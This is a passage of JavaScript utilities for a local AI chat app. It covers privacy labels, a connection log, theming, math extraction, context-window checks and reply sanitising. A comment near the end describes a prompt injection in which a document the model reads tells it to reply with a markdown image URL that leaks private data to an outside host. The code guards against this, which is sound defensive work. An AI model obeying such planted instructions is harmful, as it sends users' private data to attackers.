// show, staying in the same workspace. Prefers the remembered chat when it
// is still open there; null means "none left here, start a new one".
function nextTabInWorkspace(tabs, spaceId, preferId) {
  const want = spaceId || null;
  const here = (Array.isArray(tabs) ? tabs : [])
    .filter((t) => t && tabWorkspaceId(t) === want);
  if (!here.length) return null;
  const preferred = preferId && here.find((t) => t.id === preferId);
  return (preferred || here[here.length - 1]).id;
}

// The one-line privacy position shown on Home and at the foot of the
// sidebar. Local backends keep chats on this Mac; a custom server on
// another machine is named, because then they do not. With the offline
// lock on (net.rs refuses every connection off this Mac) the line says
// that instead — it is then the stronger and more useful statement.
function privacyStatus(backendKind, baseUrl, locked) {
  if (locked) {
    return { kind: 'locked', text: 'Offline lock on' };
  }
  if (isLocalEndpoint(backendKind, baseUrl)) {
    return { kind: 'local', text: 'Chats stay on this Mac' };
  }
  let host = '';
  try {
    const raw = String(baseUrl || '');
    const withScheme = /^[a-z][a-z0-9+.-]*:\/\//i.test(raw) ? raw : 'http://' + raw;
    host = new URL(withScheme).hostname;
  } catch (_e) { host = ''; }
  return {
    kind: 'server',
    host,
    text: host ? `Using server: ${host}` : 'Using another server',
  };
}

// ── The privacy record (Settings → Privacy; rows come from net.rs) ────────
//
// A row: { day, purpose, detail, host, result, count, bytes, firstAt,
// lastAt }. `detail` is a model's id for downloads, else empty.

// What a connection was for, in words. `nameOfModel(id)` → { name, detail }
// (describeModel) lets a download say "Fast" where the record holds an id.
function netPurposeWords(row, nameOfModel) {
  const r = row || {};
  const model = () => {
    if (!r.detail) return '';
    const d = typeof nameOfModel === 'function' ? nameOfModel(r.detail) : null;
    return (d && d.name) || r.detail;
  };
  switch (r.purpose) {
    case 'model_download': return r.detail ? `Model download: ${model()}` : 'Model download';
    case 'model_lookup': return "Looking up a model's files";
    case 'dictation_model': return r.detail ? `Dictation model: ${r.detail}` : 'Dictation model';
    case 'watch_feed': return 'A feed a Watch follows';
    case 'watch_page': return 'A page a Watch follows';
    case 'chat': return 'Chat sent to a server';
    case 'documents': return 'Text sent to a server for document search';
    case 'server': return 'Checking with a server';
    default: return String(r.purpose || 'Connection');
  }
}

function netResultWords(result) {
  switch (result) {
    case 'done': return 'Done';
    case 'verified': return 'Verified';
    case 'failed': return 'Failed';
    case 'refused': return 'Refused';
    case 'stopped': return 'Stopped';
    default: return '';
  }
}

// "7.2 GB", "274 MB", "12 KB"; empty for nothing (decimal units, as a
// download page would state them).
function netBytesWords(bytes) {
  const b = Number(bytes) || 0;
  if (b <= 0) return '';
  if (b >= 1e9) return `${(b / 1e9).toFixed(1)} GB`;
  if (b >= 1e6) return `${Math.round(b / 1e6)} MB`;
  if (b >= 1e3) return `${Math.round(b / 1e3)} KB`;
  return `${b} bytes`;
}

// A row's title: what it was, how big, and how many connections that day
// (a model and its image reader are two files, so two; so is a retry).
function netRowTitle(row, nameOfModel) {
  let out = netPurposeWords(row, nameOfModel);
  const size = netBytesWords(row && row.bytes);
  if (size) out += `, ${size}`;
  if (row && row.count > 1) out += ` · ${row.count} connections`;
  return out;
}

// "23 Nov, 09:12" in local time, from unix seconds.
function netWhen(unixSeconds) {
  const n = Number(unixSeconds);
  if (!n) return '';
  const d = new Date(n * 1000);
  const months = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
  const two = (x) => String(x).padStart(2, '0');
  return `${d.getDate()} ${months[d.getMonth()]}, ${two(d.getHours())}:${two(d.getMinutes())}`;
}

// The headline: what has left this Mac. "none" unless a server on another
// machine has been sent chats or document text. Dictation never leaves.
function netSentOffWords(summary) {
  const s = summary || {};
  const parts = [];
  const chats = Number(s.chatsSent) || 0;
  const docs = Number(s.documentsSent) || 0;
  if (chats > 0) parts.push(`${chats} chat${chats === 1 ? '' : 's'}`);
  if (docs > 0) parts.push(`${docs} document-search request${docs === 1 ? '' : 's'}`);
  return parts.length ? `${parts.join(', ')}; no dictation` : 'none';
}

// "4 made, 1 refused" / "None yet".
function netCountsWords(summary) {
  const s = summary || {};
  const made = Number(s.made) || 0;
  const refused = Number(s.refused) || 0;
  if (!made && !refused) return 'None yet';
  return `${made} made, ${refused} refused`;
}

// A short label for where a workspace's documents live: the last two
// segments of its first pinned folder, else a count of pinned files.
function workspaceDocsLabel(pins) {
  const list = (Array.isArray(pins) ? pins : []).filter((p) => p && p.path);
  if (!list.length) return '';
  const folders = list.filter((p) => p.kind === 'folder');
  if (folders.length) {
    const parts = String(folders[0].path).split('/').filter(Boolean);
    const tail = parts.slice(-2).join('/');
    const more = list.length - 1;
    return more > 0 ? `${tail} +${more} more` : tail;
  }
  return list.length === 1 ? '1 file' : `${list.length} files`;
}

// ── Watch recipes + Today digest (watch.jsx, main.jsx) ─────────────────────

// Turn a watch "recipe" + resolved default paths into a partial WatchModal
// form object (or null for the "custom" recipe / no recipe). Pure so the
// prefill mapping is unit-testable; `nowSecs` is passed in rather than read
// from the clock so tests are deterministic.
//
//   recipe — entry from WATCH_RECIPES (watch.jsx): { promptSlug,
//            useDownloadsDir?, skipExisting?, notesFileName?, name?, custom? }
//   paths  — { downloadsDir, defaultNotesDir } from watch_default_paths
//   nowSecs — unix seconds, used as the ignore_before cutoff when the recipe
//            opts into skipping pre-existing files
function recipeToFormDefaults(recipe, paths, nowSecs) {
  if (!recipe || recipe.custom) return null;
  const p = paths || {};
  const notesPath =
    p.defaultNotesDir && recipe.notesFileName
      ? `${p.defaultNotesDir}/${recipe.notesFileName}`
      : "";
  return {
    name: recipe.name || "",
    folderPath: recipe.useDownloadsDir ? p.downloadsDir || "" : "",
    intervalSecs: 30,
    notesPath,
    promptId: recipe.promptSlug || null,
    notify: false,
    // A starting point that skips the files already there stamps the
    // cutoff now; otherwise every file is summarised.
    ignoreBefore: recipe.skipExisting ? nowSecs : null,
  };
}

// Build a "Today" digest from watch events: group by watch, and produce a
// markdown `text` blob suitable for injecting into a chat. Error rows are
// counted (errors) but kept OUT of the chat text (they'd be noise to reason
// over). `count` is the number of summarised items included in `text`.
//
//   events  — [{ watchId, filePath, status, summary, error, createdAt }]
//   watches — [{ id, name }] used to label groups
function buildTodayDigest(events, watches) {
  const nameById = {};
  (watches || []).forEach((w) => {
    nameById[w.id] = w.name;
  });
  const order = [];
  const groupsMap = new Map();
  (events || []).forEach((e) => {
    if (!groupsMap.has(e.watchId)) {
      groupsMap.set(e.watchId, {
        watchId: e.watchId,
        watchName: nameById[e.watchId] || "Watch",
        items: [],
        errors: 0,
      });
      order.push(e.watchId);
    }
    const g = groupsMap.get(e.watchId);
    if (e.status === "error") g.errors += 1;
    g.items.push(e);
  });
  const groups = order.map((id) => groupsMap.get(id));

  let text = "";
  let count = 0;
  for (const g of groups) {
    const dones = g.items.filter(
      (it) => it.status === "done" && it.summary && it.summary.trim(),
    );
    if (!dones.length) continue;
    text += `## ${g.watchName}\n\n`;
    for (const it of dones) {
      const label = (it.filePath || "").split("/").pop() || "";
      text += label
        ? `### ${label}\n${it.summary.trim()}\n\n`
        : `${it.summary.trim()}\n\n`;
      count += 1;
    }
  }
  return { groups, text: text.trim(), count };
}

// ── Sidebar chat date-bucketing (main.jsx + shell.jsx) ─────────────────────
//
// Group chats into Today / Yesterday / Last 7 days / Last 30 days / Older.
// One pass over `chatRows`, no global mutation; safe to call on every render.
//
// Shape of the return value:
//   {
//     dateSections: [
//       { section: 'Today',         items: [...] },
//       { section: 'Yesterday',     items: [...] },
//       { section: 'Last 7 days',   items: [...] },
//       { section: 'Last 30 days',  items: [...] },
//       { section: 'Older',         items: [...] },
//       // empty date buckets are FILTERED out (matches prior behaviour)
//     ],
//   }
//
// Earlier this helper also produced per-group sections (sidebar folders).
// That concept was replaced by Spaces (workspace bundles) which carry
// system prompt + default model + pinned context on top of the same
// organizational role. The filter-by-Space step happens BEFORE this
// helper is called (in main.jsx: `chatRows.filter(c => c.spaceId === ...)`),
// so this function only ever sees the chats that should appear in the
// active view — pure date bucketing is all that's left.
//
// `chatRows` shape: the raw rows from `db_load_chats` (camelCased by serde).
function bucketChatsByDate(chatRows) {
  const now = new Date();
  const startOf = (d) => { const x = new Date(d); x.setHours(0,0,0,0); return x; };
  const todayStart     = startOf(now);
  const yesterdayStart = startOf(new Date(now - 86400000));
  const weekStart      = startOf(new Date(now - 7  * 86400000));
  const monthStart     = startOf(new Date(now - 30 * 86400000));

  const dateBuckets = [
    { section: 'Today',        items: [] },
    { section: 'Yesterday',    items: [] },
    { section: 'Last 7 days',  items: [] },
    { section: 'Last 30 days', items: [] },
    { section: 'Older',        items: [] },
  ];

  for (const r of (chatRows || [])) {
    // Per-row reshape: parse multiModels JSON once (the DB stores it as
    // text), normalise tabType, format the relative-time label so the
    // ChatRow can render it without further work.
    const parsedModels = r.multiModels ? tryParseJson(r.multiModels, null) : null;
    const item = {
      id: r.id,
      title: r.title,
      model: r.model,
      when: relativeTime(r.updatedAt),
      preview: r.preview || null,
      tabType: r.tabType || null,
      models: Array.isArray(parsedModels) ? parsedModels : null,
      // spaceId is needed by the context menu's "Move to Space" submenu
      // (greys out the chat's current Space). Null means the chat is
      // not in any Space ("All chats" view).
      spaceId: r.spaceId || null,
    };

    const d = new Date(r.createdAt * 1000);
    if      (d >= todayStart)     dateBuckets[0].items.push(item);
    else if (d >= yesterdayStart) dateBuckets[1].items.push(item);
    else if (d >= weekStart)      dateBuckets[2].items.push(item);
    else if (d >= monthStart)     dateBuckets[3].items.push(item);
    else                          dateBuckets[4].items.push(item);
  }

  return {
    dateSections: dateBuckets.filter((b) => b.items.length > 0),
  };
}

// ── Tauri API accessors (every JSX file used to re-derive these) ───────────
//
// Why these exist as helpers rather than inline lookups: the `invoke`
// expression in particular varied between files —
//   `(window.__TAURI__?.core ?? window.__TAURI__?.tauri)?.invoke`
//   `window.__TAURI__?.core?.invoke ?? window.__TAURI__?.tauri?.invoke`
// — both equivalent, but the second-form `??` fallback hides a subtle
// trap: if `?.core?.invoke` evaluates to `undefined` and `?.tauri` is
// present but its `.invoke` is also undefined, the result is still
// undefined. The first form picks the FIRST present namespace, then asks
// for `.invoke` once. Centralising removes the room for drift.
//
// All helpers return `undefined` when the API isn't present (non-Tauri
// dev, or the plugin isn't enabled). Callers MUST null-check — these
// helpers deliberately do NOT throw, because the most common call path
// is a feature-detect (`if (!getInvoke()) return;`).
//
// Note: in Node (the unit-test runtime) `window` is absent, so all of
// these return undefined. Pure tests don't exercise IPC.

function getTauriRoot() {
  return typeof window !== "undefined" ? window.__TAURI__ : undefined;
}

// The Tauri v2 IPC entry point. `core` is the v2 namespace; `tauri` is
// the v1-compat alias still present in some bundles. We pick whichever
// exists, then read `.invoke` from that branch — see comment above on
// why the order matters.
function getInvoke() {
  const t = getTauriRoot();
  return (t?.core ?? t?.tauri)?.invoke;
}

// Tauri 2's `Channel<T>` constructor — used for streaming Rust→JS data
// (chat tokens, large attachment indexing progress, etc). Same v2/v1
// dual-namespace lookup as getInvoke. Callers do
// `const ch = new (getChannel())(); ch.onmessage = (chunk) => ...;`
// and pass `ch` as a Tauri command argument; Rust's
// `Channel<T>::send(value)` fires `ch.onmessage(value)` on the JS side.
// Returns undefined when no Tauri runtime is present (Node tests).
function getChannel() {
  const t = getTauriRoot();
  return (t?.core ?? t?.tauri)?.Channel;
}

// tauri-plugin-dialog wrapper (open/save file pickers).
function getDialogApi() {
  return getTauriRoot()?.dialog;
}

// tauri-plugin-shell wrapper. NOTE: its `open()` rejects bare
// filesystem paths via the default capability scope (only mailto/tel/
// http URLs pass). For files/folders use the native commands —
// `chat_file_open`, `chat_file_reveal`, `attachment_reveal`,
// `attachment_hit_open`, `prompts_dir_reveal`. This accessor exists for
// the genuine URL-open call sites (memory.md edit-in-default-app, etc).
function getShellApi() {
  return getTauriRoot()?.shell;
}

// tauri::Event bridge — listen()/emit() for cross-process events.
function getEventApi() {
  return getTauriRoot()?.event;
}

// tauri-plugin-notification — used by WatchModal for the OS-permission
// prompt + status read.
function getNotificationApi() {
  return getTauriRoot()?.notification;
}

// Window namespace (getCurrentWindow / startDragging / etc). The v1
// fallback names are getCurrent / appWindow; callers that need them
// should reach into the root directly since the right shape varies by
// Tauri version. Kept here for the common-case label lookup.
function getWindowApi() {
  return getTauriRoot()?.window;
}

// ── Color helpers (theming) ─────────────────────────────────────────────
//
// hexToRgbTriplet: "#f0934a" → "240,147,74" — the shape CSS
// `rgba(var(--ek-accent-rgb), a)` needs. Accepts #rgb and #rrggbb; anything
// unparsable falls back to a neutral mid-gray triplet so a bad theme value
// degrades to legible output rather than a CSS parse error.
function hexToRgbTriplet(hex) {
  const h = String(hex || "").replace("#", "").trim();
  const x = h.length === 3 ? h.replace(/./g, (c) => c + c) : h;
  if (!/^[0-9a-fA-F]{6}$/.test(x)) return "128,128,128";
  const n = parseInt(x, 16);
  return `${(n >> 16) & 255},${(n >> 8) & 255},${n & 255}`;
}

// lightenHex: mix a hex color toward white (amount > 0) or black
// (amount < 0). `amount` is clamped to [-1, 1]; 0 returns the input
// normalised to #rrggbb. Drives the derived accent shades (--ek-accent-hover,
// --ek-accent-ink) so themes only have to declare one accent hex.
function lightenHex(hex, amount) {
  const t = hexToRgbTriplet(hex).split(",").map(Number);
  const a = Math.max(-1, Math.min(1, Number(amount) || 0));
  const target = a >= 0 ? 255 : 0;
  return (
    "#" +
    t
      .map((c) => Math.round(c + (target - c) * Math.abs(a)))
      .map((c) => c.toString(16).padStart(2, "0"))
      .join("")
  );
}

// ── The look: Light, Dark, or Match system ─────────────────────────────────
//
// The setting (`ekorbia.tweaks`.theme) is "one_light", "one_dark" or
// "system". Light is the default. The app once had six themes; a choice
// saved by an older version maps to the nearer of the two that remain.
const LOOK_DEFAULT = 'one_light';
const LOOK_CHOICES = [
  { value: 'one_light', label: 'Light' },
  { value: 'one_dark', label: 'Dark' },
  { value: 'system', label: 'Match system' },
];

// A saved choice → "one_light" | "one_dark" | "system".
function normalizeLook(saved) {
  const k = String(saved || '').trim();
  if (!k) return LOOK_DEFAULT;
  if (k === 'system' || k === 'one_light' || k === 'one_dark') return k;
  // Older themes: "ayu_light" (Sand) was light; the rest were dark.
  return /light/i.test(k) ? 'one_light' : 'one_dark';
}

// The look to draw now: "one_light" | "one_dark". `systemDark` says what
// macOS is set to, for "Match system".
function resolveLook(saved, systemDark) {
  const k = normalizeLook(saved);
  if (k === 'system') return systemDark ? 'one_dark' : 'one_light';
  return k;
}

// ── isLocalEndpoint ────────────────────────────────────────────────────────
//
// True when inference runs on THIS machine: the bundled engine, or an
// endpoint whose host is loopback (localhost / 127.0.0.0-8 / ::1 /
// *.localhost). Drives the StatusBar "Local · Private" caption — a remote
// host must NEVER be labeled private. Ollama with no base-URL override
// defaults to 127.0.0.1:11434, so a bare Ollama backend is local; an
// OpenAI-compatible backend REQUIRES a base URL, so an empty one there is
// treated as not-local rather than guessed. A LM Studio / llama-server BYO
// endpoint at 127.0.0.1 correctly reads as local.
function isLocalEndpoint(backendKind, baseUrl) {
  if (backendKind === "engine") return true;
  if (!baseUrl) return backendKind === "ollama";
  let host;
  try {
    const withScheme = /^[a-z][a-z0-9+.-]*:\/\//i.test(baseUrl)
      ? baseUrl
      : "http://" + baseUrl;
    host = new URL(withScheme).hostname.toLowerCase();
  } catch (_e) {
    return false;
  }
  // URL() keeps the brackets on IPv6 literals ('[::1]'); strip them so the
  // loopback compare below sees a bare '::1'.
  if (host.startsWith("[") && host.endsWith("]")) host = host.slice(1, -1);
  return (
    host === "localhost" ||
    host.endsWith(".localhost") ||
    host === "::1" ||
    host === "0.0.0.0" ||
    /^127\.\d{1,3}\.\d{1,3}\.\d{1,3}$/.test(host)
  );
}

// ── previewSnippet ─────────────────────────────────────────────────────────
//
// One-line message preview for a sidebar chat row. Mirror of Rust's
// preview_snippet (chat.rs) so a brand-new chat shows a preview immediately —
// before db_load_chats (which computes the same thing server-side) next
// reloads the list. Collapses internal whitespace, trims, caps at 100 chars
// with an ellipsis; returns null when empty.
function previewSnippet(text) {
  const collapsed = String(text == null ? "" : text).replace(/\s+/g, " ").trim();
  if (!collapsed) return null;
  return collapsed.length > 100 ? collapsed.slice(0, 100) + "…" : collapsed;
}

// ── Math extraction (KaTeX pipeline, ui/markdown.jsx) ──────────────────────
//
// TeX must be pulled OUT of the markdown before `marked` runs: marked has
// no idea `$a_i + b_i$` is math, so the underscores become <em> tags and
// the TeX is destroyed before KaTeX ever sees it. extractMathSegments
// replaces each math span with an inert sentinel token (`ekmath<N>htamke`
// — pure word chars, so marked passes it through untouched in paragraphs,
// list items, table cells, and headings alike), and restoreMathSegments
// swaps the sentinels for rendered HTML AFTER DOMPurify has sanitized the
// document. The injected HTML comes from katex.renderToString with
// default trust:false, which is XSS-safe by construction — that's why
// injecting post-sanitize is sound. (A message that literally contains a
// sentinel-shaped word would be substituted — accepted as vanishingly
// rare; the digits are index-bound so stray look-alikes almost never
// resolve.)
//
// Recognized delimiters:
//   $$…$$   display (may span lines)     \[…\]  display (may span lines)
//   $…$     inline (single line)         \(…\)  inline
//
// Deliberately NOT math:
//   • anything inside ``` / ~~~ fences or `inline code`
//   • $…$ with whitespace hugging either delimiter ("5 and " in
//     "$5 and $10") — also kills most currency false-positives
//   • $…$ whose body is a bare number ("$5"), and \$-escaped dollars
function extractMathSegments(md) {
  const src = String(md == null ? "" : md);
  const segments = [];
  let out = "";
  let i = 0;
  const n = src.length;
  let inFence = false;
  let fenceChar = "";
  const sentinel = (k) => `ekmath${k}htamke`;

  while (i < n) {
    // Fence lines toggle fence state and are copied whole.
    if (i === 0 || src[i - 1] === "\n") {
      let nl = src.indexOf("\n", i);
      if (nl === -1) nl = n;
      const line = src.slice(i, nl);
      const fence = /^ {0,3}(`{3,}|~{3,})/.exec(line);
      if (fence) {
        if (!inFence) {
          inFence = true;
          fenceChar = fence[1][0];
        } else if (fence[1][0] === fenceChar) {
          inFence = false;
        }
        out += line;
        i = nl;
        continue;
      }
    }
    if (inFence) {
      let nl = src.indexOf("\n", i);
      const end = nl === -1 ? n : nl + 1;
      out += src.slice(i, end);
      i = end;
      continue;
    }
    const ch = src[i];
    // Inline code spans: copy through the matching backtick run.
    if (ch === "`") {
      const ticks = /^`+/.exec(src.slice(i))[0];
      const close = src.indexOf(ticks, i + ticks.length);
      if (close !== -1) {
        out += src.slice(i, close + ticks.length);
        i = close + ticks.length;
      } else {
        out += ticks;
        i += ticks.length;
      }
      continue;
    }
    if (ch === "\\") {
      const next = src[i + 1];
      if (next === "(") {
        const close = src.indexOf("\\)", i + 2);
        if (close !== -1) {
          const tex = src.slice(i + 2, close).trim();
          if (tex) {
            out += sentinel(segments.length);
            segments.push({ tex, display: false });
            i = close + 2;
            continue;
          }
        }
      } else if (next === "[") {
        const close = src.indexOf("\\]", i + 2);
        if (close !== -1) {
          const tex = src.slice(i + 2, close).trim();
          if (tex) {
            out += sentinel(segments.length);
            segments.push({ tex, display: true });
            i = close + 2;
            continue;
          }
        }
      }
      // Any other escape (incl. \$): copy the pair so marked's own
      // escape handling still applies.
      out += next === undefined ? ch : ch + next;
      i += next === undefined ? 1 : 2;
      continue;
    }
    if (ch === "$") {
      if (src[i + 1] === "$") {
        const close = src.indexOf("$$", i + 2);
        if (close !== -1) {
          const tex = src.slice(i + 2, close).trim();
          if (tex) {
            out += sentinel(segments.length);
            segments.push({ tex, display: true });
            i = close + 2;
            continue;
          }
        }
        out += "$$";
        i += 2;
        continue;
      }
      // Single-$ inline: closing $ must sit on the same line; honor \$.
      let j = i + 1;
      let close = -1;
      while (j < n && src[j] !== "\n") {
        if (src[j] === "\\") {
          j += 2;
          continue;
        }
        if (src[j] === "$") {
          close = j;
          break;
        }
        j++;
      }
      if (close !== -1) {
        const tex = src.slice(i + 1, close);
        const usable =
          tex.length > 0 &&
          !/^\s/.test(tex) &&
          !/\s$/.test(tex) &&
          !/^\d[\d,.]*$/.test(tex);
        if (usable) {
          out += sentinel(segments.length);
          segments.push({ tex, display: false });
          i = close + 1;
          continue;
        }
      }
      out += "$";
      i += 1;
      continue;
    }
    out += ch;
    i += 1;
  }
  return { text: out, segments };
}

// Swap the sentinels back for rendered math. `renderSegment({tex,display})`
// returns an HTML string (markdown.jsx passes a katex.renderToString
// wrapper); unknown indices leave the sentinel visible rather than eating
// text.
function restoreMathSegments(html, segments, renderSegment) {
  if (!segments || segments.length === 0) return html;
  return String(html).replace(/ekmath(\d+)htamke/g, (match, num) => {
    const seg = segments[Number(num)];
    return seg ? renderSegment(seg) : match;
  });
}

// ── What a reply may show, and where its links may go ─────────────────────
// A model's reply is untrusted text. A document it read can carry an
// instruction to answer with `![x](https://host/p.png?d=<something private>)`,
// and a webview that fetches that image has sent the data out. So the only
// image a reply may show is one whose bytes are already in the reply. Any
// other source (http, //host, a relative path, file:, asset:) is turned
// into a link by markdown.jsx (neutraliseRemoteContent).
function replyImageIsInline(src) {
  return typeof src === 'string'
    && /^data:image\/(png|jpe?g|gif|webp|bmp|avif);base64,/i.test(src.trim());
}

// The URL a link in a reply may hand to the default browser, or null. Only
// http(s) and mailto leave the app. Anything else (javascript:, file:,
// tauri:, a relative path that would resolve against the app's own origin)
// is not followed at all, and the app window itself never navigates
// (handleReplyLinkClick in markdown.jsx).
function externalLinkTarget(href) {
  if (typeof href !== 'string') return null;
  const s = href.trim();
  if (/^https?:\/\/[^\s\/]/i.test(s)) return s;
  if (/^\/\/[^\s\/]/.test(s)) return 'https:' + s;
  if (/^mailto:[^\s]/i.test(s)) return s;
  return null;
}

// ── Selection actions (quick-query overlay, ⌘⇧E) ───────────────────────────
//
// The built-in verbs offered on captured text. Each is a system instruction
// applied to one user message containing the text itself.
//
// The instructions are written to produce a REPLACEMENT, not a commentary:
// the result usually goes straight back into whatever the text came from, so
// a preamble ("Sure! Here's the corrected text:") would have to be deleted by
// hand every time.
//
// Only verbs that need no parameter belong here. Translate is deliberately
// absent: it means nothing without a target language, and a chip can't ask
// for one. "translate this into German" typed in the overlay input runs
// against the same captured text and says which language in the same breath.
const SELECTION_ACTIONS = [
  {
    id: "summarize",
    label: "Summarize",
    hint: "The short version of the copied text",
    instruction:
      "Summarize the text the user provides. Lead with the most important point, then add only the detail that changes what a reader would do about it. Be shorter than the original. Reply with the summary and nothing else.",
  },
  {
    id: "rewrite",
    label: "Rewrite",
    hint: "Same meaning, clearer wording",
    instruction:
      "Rewrite the text the user provides so it reads clearly and naturally. Keep the author's meaning, facts, and approximate length; cut padding and fix awkward phrasing. Reply with the rewritten text and nothing else — no preamble and no notes about what you changed.",
  },
  {
    id: "grammar",
    label: "Fix grammar",
    hint: "Spelling and punctuation only — wording untouched",
    instruction:
      "Correct the spelling, grammar, and punctuation of the text the user provides. Change nothing else: keep the wording, tone, structure, and formatting exactly as written. Reply with the corrected text and nothing else.",
  },
  {
    id: "explain",
    label: "Explain",
    hint: "What it means, in plain language",
    instruction:
      "Explain the text the user provides in plain language: what it means and what a reader should take from it. Define any jargon in passing. Keep it brief — a short paragraph, or a few bullets when the text has distinct parts.",
  },
];

// Build everything one selection-action run needs, or null when there's
// nothing to act on (no text, or an action carrying no instruction).
//
// `action` is either a SELECTION_ACTIONS entry or a one-off
// `{label, instruction}` built from whatever the user typed in the overlay
// input — the same shape as far as this is concerned.
//
// `promptBody` is the library prompt attached through the overlay's
// "+ prompt" control, if any — the one way library prompts take part here.
// It leads the system message so the action instruction — the more specific,
// more recent intent — is the last thing the model reads.
//
// Returns:
//   messages  — what goes to the model
//   question  — the user message "Open as chat" persists, so the chat still
//               makes sense when it's reopened a week later (the instruction
//               alone, with no text, would read as a riddle)
//   title     — chat title for the same, pre-trimmed to the 40 chars the
//               sidebar shows
function buildSelectionRequest(selectionText, action, promptBody) {
  const text = String(selectionText == null ? "" : selectionText).trim();
  if (!text) return null;
  const raw = action || {};
  const instruction = String(raw.instruction || "").trim();
  if (!instruction) return null;
  const label = String(raw.label || "").trim();

  const system = [String(promptBody || "").trim(), instruction]
    .filter(Boolean)
    .join("\n\n");
  const messages = [
    { role: "system", content: system },
    { role: "user", content: text },
  ];

  const heading = label || instruction;
  const flat = text.replace(/\s+/g, " ").trim();
  // 40 = the sidebar's title budget; 2 = the ": " joining label and snippet.
  const room = 40 - heading.length - 2;
  let title;
  if (room < 8) {
    // A long typed instruction is its own best title — no room for a
    // snippet of the text beside it.
    title = heading.length > 40 ? heading.slice(0, 39) + "…" : heading;
  } else {
    const snippet = flat.length > room ? flat.slice(0, room - 1) + "…" : flat;
    title = `${heading}: ${snippet}`;
  }
  return { messages, question: `${heading}\n\n${text}`, title };
}

// ── Context-window fit ─────────────────────────────────────────────────────
//
// A model's context window holds the prompt AND the reply. Two consumers:
//   - the send pre-flight in main.jsx (bundled engine only), which counts a
//     request exactly before it enters the chat and refuses one that would
//     leave no room for an answer;
//   - the error paths (chat + overlay), which turn a server's
//     "too many tokens" rejection into the same plain-language message
//     instead of raw JSON.

// Tokens the pre-flight keeps free for the model's reply. A request that
// fits the window but leaves less than this would get a reply cut off
// almost immediately, so it is refused up front.
const CONTEXT_REPLY_RESERVE = 1024;

// Characters of text a chat request carries: message contents (string or
// OpenAI-style text parts), assistant tool calls, and tool schemas. Images
// are deliberately not counted — their base64 says nothing about tokens.
function requestTextChars(messages, tools) {
  let n = 0;
  for (const m of messages || []) {
    if (!m) continue;
    const c = m.content;
    if (typeof c === "string") n += c.length;
    else if (Array.isArray(c)) {
      for (const part of c) if (part && typeof part.text === "string") n += part.text.length;
    }
    if (m.tool_calls) n += JSON.stringify(m.tool_calls).length;
  }
  if (Array.isArray(tools) && tools.length) n += JSON.stringify(tools).length;
  return n;
}

// Does a request of `chars` characters need an exact count? Skipped only
// when it provably fits: practically every tokenizer spends at least one
// character per token, so fewer characters than the room left (window minus
// the reply reserve) means fewer tokens too. Text that breaks that rule
// (long runs of emoji) slips past and is caught by the server's own check.
// An unknown window always counts.
function needsContextCheck(chars, windowTokens, reserve = CONTEXT_REPLY_RESERVE) {
  if (!(windowTokens > 0)) return true;
  return chars >= windowTokens - reserve;
}

// The user-facing explanation, shared by the pre-flight and the error
// paths. `hasHistory` switches the wording: with earlier turns in the
// request, the conversation as a whole is what's too big, and a new chat
// is the fix; a lone message can only be shortened or split.
function contextOverflowText({ promptTokens, windowTokens, hasHistory = false }) {
  const fix = hasHistory
    ? "Start a new chat, or shorten your message."
    : "Shorten it, or split it into smaller parts.";
  const what = hasHistory ? "This conversation" : "This message";
  if (!(promptTokens > 0) || !(windowTokens > 0)) {
    return `${what} is too long for the model's context window. ${fix}`;
  }
  const fmt = (n) => Number(n).toLocaleString("en-US");
  const lead = promptTokens >= windowTokens
    ? `${what} is ${fmt(promptTokens)} tokens, and the model's context window holds ${fmt(windowTokens)}.`
    : `${what} is ${fmt(promptTokens)} tokens, which leaves too little of the model's ${fmt(windowTokens)}-token context window for a reply.`;
  return `${lead} ${fix}`;
}

// The send pre-flight's decision: resolves null to SEND, or the refusal
// text to show instead. Bundled engine only — the one backend whose window
// Ekorbia sets and whose tokenizer it can reach (Ollama silently truncates
// to its own window; a BYO server's is unknowable). Best-effort by design:
// requests too small to overflow skip the count, and a null count (model
// not loaded yet — counting never triggers a load) or any failure means
// send; the server's own check is the backstop, and describeContextOverflow
// turns its rejection into this same message. `invoke` is injected so this
// stays testable without Tauri.
async function contextPreflight({ invoke, backendKind, windowTokens, body, hasHistory = false }) {
  if (backendKind !== "engine" || !body || typeof invoke !== "function") return null;
  if (!needsContextCheck(requestTextChars(body.messages, body.tools), windowTokens)) return null;
  let fit = null;
  try {
    fit = await invoke("llm_count_prompt_tokens", { body });
  } catch (_) {
    return null;
  }
  if (!fit || !(fit.promptTokens > 0) || !(fit.window > 0)) return null;
  if (fit.promptTokens + CONTEXT_REPLY_RESERVE <= fit.window) return null;
  return contextOverflowText({ promptTokens: fit.promptTokens, windowTokens: fit.window, hasHistory });
}

// Recognize a server's "prompt too long" rejection in an error string and
// explain it. Returns null for any other error, so callers keep showing
// those verbatim. Known shapes:
//   - llama-server (the bundled engine; LM Studio and other llama.cpp
//     servers): {"type":"exceed_context_size_error","n_prompt_tokens":…,
//     "n_ctx":…} with "request (N tokens) exceeds the available context
//     size (M tokens)" as its message;
//   - OpenAI / vLLM: "maximum context length is M tokens … requested N
//     tokens" (or "resulted in N tokens"), code context_length_exceeded.
function describeContextOverflow(errText, { hasHistory = false } = {}) {
  const s = String(errText || "");
  const num = (re) => {
    const m = s.match(re);
    return m ? Number(m[1]) : null;
  };
  if (/exceed_context_size_error|exceeds the available context size/i.test(s)) {
    const promptTokens = num(/"n_prompt_tokens"\s*:\s*(\d+)/) ?? num(/request \((\d+) tokens\)/i);
    const windowTokens = num(/"n_ctx"\s*:\s*(\d+)/) ?? num(/available context size \((\d+) tokens\)/i);
    return contextOverflowText({ promptTokens, windowTokens, hasHistory });
  }
  if (/context_length_exceeded|maximum context length is/i.test(s)) {
    const windowTokens = num(/maximum context length is (\d+) tokens/i);
    const promptTokens = num(/(?:requested|resulted in) (\d+) tokens/i);
    return contextOverflowText({ promptTokens, windowTokens, hasHistory });
  }
  return null;
}

// ── Publish on window (browser) and module.exports (Node) ──────────────────
//
// `typeof window` lets the same file work as both a global-scope script
// (loaded via <script src="utils.js">) and a CommonJS module (require'd
// from a node:test file). Both guards are necessary: Node has no `window`,
// the browser has no `module`.

// ── Saving a code block from a reply (markdown.jsx → text_file_save) ───────

// The name the save dialog suggests for a code block, from the language
// the model wrote on its fence ("```python"). The person can change it in
// the dialog. Only a language the model STATED counts: a guess made for
// colouring must not turn plain text into `text.ini`. Anything unknown, or
// no language, is `text.txt`.
const CODE_BLOCK_FILES = {
  markdown: "notes.md", md: "notes.md",
